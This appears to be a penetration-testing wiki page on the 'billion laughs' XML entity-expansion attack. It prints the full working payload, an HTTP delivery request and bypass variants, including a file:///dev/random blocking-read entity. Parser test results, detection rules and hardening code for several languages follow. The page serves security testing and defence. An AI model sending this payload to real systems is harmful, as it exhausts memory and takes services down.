# Billion Laughs Attack

A denial-of-service payload that turns a one-kilobyte XML document into gigabytes of memory using nothing but nested entity definitions — no external entities, no network access, no file reads.

> [!warning] Authorized use only
> This payload is designed to exhaust a server's memory and take the process down. Send it only against systems you own or have explicit written authorization to test for availability, and never against production. Unlike a file-read XXE, there is no "harmless proof" version — if it works, something crashes.

---

## Overview

Also called **XML entity expansion** or an **XML bomb**, the billion laughs attack exploits the fact that an XML parser substitutes entity references recursively and eagerly. It is a sibling of [[XML-eXternal-entity(XXE)-Injection]] but with an important difference: it uses only *internal* entities, so every control that blocks external entity resolution — no network egress, `file://` disabled, external DTD loading off — leaves this attack completely untouched. The only thing that stops it is a limit on expansion itself.

The document defines ten levels of entities, each one referencing the level below it ten times:

- `lol` is the 3-byte string `lol`
- `lol1` is ten `lol`s → 30 bytes
- `lol2` is ten `lol1`s → 300 bytes
- …
- `lol9` is ten `lol8`s → **10⁹ × 3 bytes ≈ 3 GB**

A parser that expands `&lol9;` allocates roughly three gigabytes of memory from a payload under a kilobyte on the wire. That amplification ratio — about a million to one — is what makes it dangerous: a handful of concurrent requests exhausts a server that a conventional flood could not touch.

Reach for this when testing any endpoint that parses XML and the engagement scope explicitly covers availability: SOAP services, XML-RPC, SAML assertion consumers, RSS/Atom ingesters, `.docx`/`.xlsx`/`.svg` upload handlers, and configuration importers.

---

## The Payload

```xml
<?xml version="1.0"?>
<!DOCTYPE lolz [
 <!ENTITY lol "lol">
 <!ELEMENT lolz (#PCDATA)>
 <!ENTITY lol1 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">
 <!ENTITY lol2 "&lol1;&lol1;&lol1;&lol1;&lol1;&lol1;&lol1;&lol1;&lol1;&lol1;">
 <!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;">
 <!ENTITY lol4 "&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;">
 <!ENTITY lol5 "&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;">
 <!ENTITY lol6 "&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;">
 <!ENTITY lol7 "&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;">
 <!ENTITY lol8 "&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;">
 <!ENTITY lol9 "&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;">
]>
<lolz>&lol9;</lolz>
```

Reading it line by line:

| Line | Role |
|---|---|
| `<!DOCTYPE lolz [ ... ]>` | Opens the internal DTD subset — the only place internal entities can be declared. |
| `<!ENTITY lol "lol">` | The 3-byte seed. Everything above it is a multiplier. |
| `<!ELEMENT lolz (#PCDATA)>` | Declares the root element as character data. Not required for the attack, but it makes the document valid rather than merely well-formed, which helps it past schema-aware front ends. |
| `<!ENTITY lolN ...>` | Nine multiplier levels, each ×10. |
| `<lolz>&lol9;</lolz>` | The single reference that triggers the whole cascade. |

---

## How to Use

### Delivery

The document goes in the request body with an XML content type. The `DOCTYPE` must sit between the XML declaration and the root element.

```http
POST /api/import HTTP/1.1
Host: target.lab
Content-Type: application/xml
Content-Length: 792

<?xml version="1.0"?>
<!DOCTYPE lolz [ ... ]>
<lolz>&lol9;</lolz>
```

For upload-based endpoints, the same DOCTYPE works inside an `.svg`, or injected into `word/document.xml` inside a `.docx` (which is a ZIP of XML parts).

### Start small and scale up

Never send `lol9` first. Test with `lol4` (≈30 KB expanded) or `lol5` (≈300 KB), confirm that expansion is happening at all, then increase one level at a time while watching response time. This gives you a finding — "entity expansion is unbounded, confirmed to N levels" — without necessarily taking the service down, and it is the difference between a controlled test and an outage.

Signals that expansion is occurring:

- Response time climbing non-linearly as you add a level.
- Memory or CPU on the target rising during the request (if you have monitoring access).
- The parser returning the expanded content, if the value is reflected.

### Variants worth trying when the classic payload is blocked

| Variant | Idea | Why it may work when this one does not |
|---|---|---|
| **Quadratic blowup** | One entity holding ~50 KB of text, referenced ~50,000 times in the body | Defeats limits that count *nesting depth* rather than total expanded size; produces a large document without deep recursion. |
| **Parameter-entity expansion** | Same nesting using `%`-entities inside the DTD | Reaches parsers that block general-entity references in the body but still process the DTD. |
| **External-DTD expansion** | The nested entities live in a DTD fetched from your server | Bypasses inspection of the request body entirely — but requires external DTD loading, which the classic payload does not. |
| **Blocking read** | `<!ENTITY xxe SYSTEM "file:///dev/random">` | A different route to the same denial of service; covered in the module's [[Serialization-and-Templating/XML-eXternal-entity(xxe)-injection/Payloads/Payloads|Payloads]] collection. |

---

## Verifying the Impact Safely

Test locally against the same parser stack the target runs before you ever send this to a server. On this machine the payload was run against three parsers with these real results.

Save the payload as `bl.xml`, then:

```bash
xmllint --noout bl.xml
```

```text
Entity: line 1: parser error : Maximum entity amplification factor exceeded, see xmlCtxtSetMaxAmplification.
&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;
      ^
```

Python's standard-library parser:

```bash
python3 -c "import xml.etree.ElementTree as ET; ET.parse('bl.xml')"
```

```text
xml.etree.ElementTree.ParseError: limit on input amplification factor (from DTD and entities) breached: line 15, column 6
```

And with `defusedxml`, which refuses the entity declaration outright rather than metering its expansion:

```bash
python3 -c "import defusedxml.ElementTree as ET; ET.parse('bl.xml')"
```

```text
defusedxml.common.EntitiesForbidden: EntitiesForbidden(name='lol', system_id=None, public_id=None)
```

Versions on this machine, from the tools' own output: `xmllint: using libxml version 21503`, `defusedxml 0.7.1`.

> [!note]
> Those three results are the good news and the bad news at once. Current, patched parsers already defend themselves — so a modern stack is not vulnerable, and getting a clean rejection is the *expected* outcome of a test. The vulnerable population is old runtimes, vendored parsers inside appliances, embedded XML libraries in IoT and industrial gear, and language bindings that expose a "parse huge" flag someone has enabled for a legitimate reason. Confirming which parser and which version a target uses is more valuable than firing the payload blind.

> [!tip]
> When you must test the payload's real cost locally, cap the process first so a mistake does not take your own workstation down: `(ulimit -v 500000; xmllint --noent --noout bl.xml)`.

---

## Impact

| Dimension | Effect |
|---|---|
| Availability | Parser process exhausts memory and is killed by the OOM killer, or blocks a worker thread until timeout. A handful of concurrent requests can take down a whole pool. |
| Amplification | Roughly 1,000,000:1 — under 1 KB in, ~3 GB out. |
| Cost to attacker | Negligible. No authentication needed if the endpoint is public, no bandwidth, no botnet. |
| Blast radius | Shared hosting and containerised deployments: OOM pressure can evict *co-located* workloads, not just the target process. |
| Confidentiality / Integrity | None directly — this is a pure availability attack. It is often chained with XXE file reads, which use the same enabling misconfiguration. |
| Detectability | High, if anyone is watching. A single request preceding a memory spike and a process restart is an obvious correlation. |

---

## Detection

- **`<!DOCTYPE` with an internal subset in a request body.** Legitimate application XML essentially never carries inline `<!ENTITY>` declarations. Alerting on `<!ENTITY` in a body is a cheap, high-fidelity rule that catches this and most of XXE at once.
- **Repeated entity-reference density.** A body containing dozens of identical `&name;` references, or nested entity declarations where each value is a run of references to another entity, is structurally unmistakable — no schema-conformant document looks like this.
- **Parser errors naming amplification.** `Maximum entity amplification factor exceeded`, `limit on input amplification factor ... breached`, `EntitiesForbidden`, `The parser has encountered more than "64000" entity expansions` (Java/JAXP). These messages mean the control worked *and* that someone tried — log them as security events, not as noise.
- **Memory and process signals.** A sharp RSS climb in an XML-parsing worker, followed by an OOM kill or a container restart, correlated to a single inbound request. Record request IDs alongside process metrics so the correlation is possible at all.
- **Request-size to processing-time ratio.** A sub-kilobyte body that occupies a worker for seconds is anomalous in any request-handling tier. This ratio also catches the quadratic-blowup variant, which the string signature above may miss.
- **Upload scanning.** Inspect the XML parts inside `.svg`, `.docx`, `.xlsx` and `.pptx` uploads for a DOCTYPE *before* handing them to a parser.

---

## Remediation

Ordered by how completely each control kills the attack.

1. **Disable DTD processing.** No DTD means no internal entity declarations means no expansion. This is the complete fix, it also closes XXE, and almost no application legitimately needs an inline DTD.

```java
// Java / JAXP — the single most effective setting.
DocumentBuilderFactory f = DocumentBuilderFactory.newInstance();
f.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true);
```

```python
# Python — use defusedxml rather than the stdlib parsers.
import defusedxml.ElementTree as ET
ET.parse("untrusted.xml")   # raises EntitiesForbidden
```

```csharp
// .NET — prohibit DTDs on the reader.
var settings = new XmlReaderSettings { DtdProcessing = DtdProcessing.Prohibit };
using var reader = XmlReader.Create(stream, settings);
```

```php
<?php
// PHP / libxml — never opt in to entity substitution or the huge-document mode.
// LIBXML_NOENT substitutes entities; LIBXML_PARSEHUGE removes the built-in limits.
$doc = new DOMDocument();
$doc->loadXML($xml, LIBXML_NONET);
```

2. **If a DTD is genuinely required, cap expansion explicitly.** Set an entity-expansion limit, a total expanded-size limit, and a nesting-depth limit. In Java, `FEATURE_SECURE_PROCESSING` plus the `jdk.xml.entityExpansionLimit` and `jdk.xml.totalEntitySizeLimit` system properties. In libxml2-based stacks, leave the default amplification limit alone — the `xmlCtxtSetMaxAmplification` call named in the error above is what you would be raising, and there is rarely a good reason to.
3. **Never enable "parse huge" modes on untrusted input.** `LIBXML_PARSEHUGE`, `XML_PARSE_HUGE`, and equivalents exist for trusted internal documents. Enabling one globally to fix an unrelated size complaint re-opens this attack.
4. **Enforce a request body size limit** before the parser sees the data. It does not stop this payload — under 1 KB — but it stops the quadratic-blowup variant, which needs a large body.
5. **Bound the parser, not just the input.** Run parsing with a memory limit (cgroup, `ulimit -v`, container memory limit) and a hard wall-clock timeout, in a worker that can be killed and restarted without taking the request pool with it. This converts a service-wide outage into one failed request.
6. **Keep parsers current.** The verified results above show that patched libxml2 and CPython already refuse this payload. Inventory every XML parser you ship — including the vendored ones inside dependencies and appliances — and patch them on the same cadence as the application.
7. **Prefer a format without entities.** Where the interface is yours to design, JSON has no equivalent construct. This whole class is a reason to not accept XML at all.

---

## References

- OWASP XML External Entity Prevention Cheat Sheet — <https://cheatsheetseries.owasp.org/cheatsheets/XML_External_Entity_Prevention_Cheat_Sheet.html>
- OWASP Denial of Service Cheat Sheet — <https://cheatsheetseries.owasp.org/cheatsheets/Denial_of_Service_Cheat_Sheet.html>
- CWE-776: Improper Restriction of Recursive Entity References in DTDs ('XML Entity Expansion') — <https://cwe.mitre.org/data/definitions/776.html>
- CWE-400: Uncontrolled Resource Consumption — <https://cwe.mitre.org/data/definitions/400.html>
- defusedxml — attack descriptions and per-parser hardening — <https://pypi.org/project/defusedxml/>
- libxml2 — <https://gitlab.gnome.org/GNOME/libxml2>

---

## Related
- [[XML-eXternal-entity(XXE)-Injection]] — the parent concept; shares the enabling misconfiguration.
- [[Serialization-and-Templating/XML-eXternal-entity(xxe)-injection/Payloads/Payloads|Payloads]] — the module's full XXE payload collection, including the `/dev/random` blocking-read DoS.
- [[Lab-Exploiting-XXE-using-External-entities]] — worked lab for the external-entity file-read technique.
- [[Lab-Blind-XXE-with-out-of-band-interaction]] — worked lab for blind XXE detection.
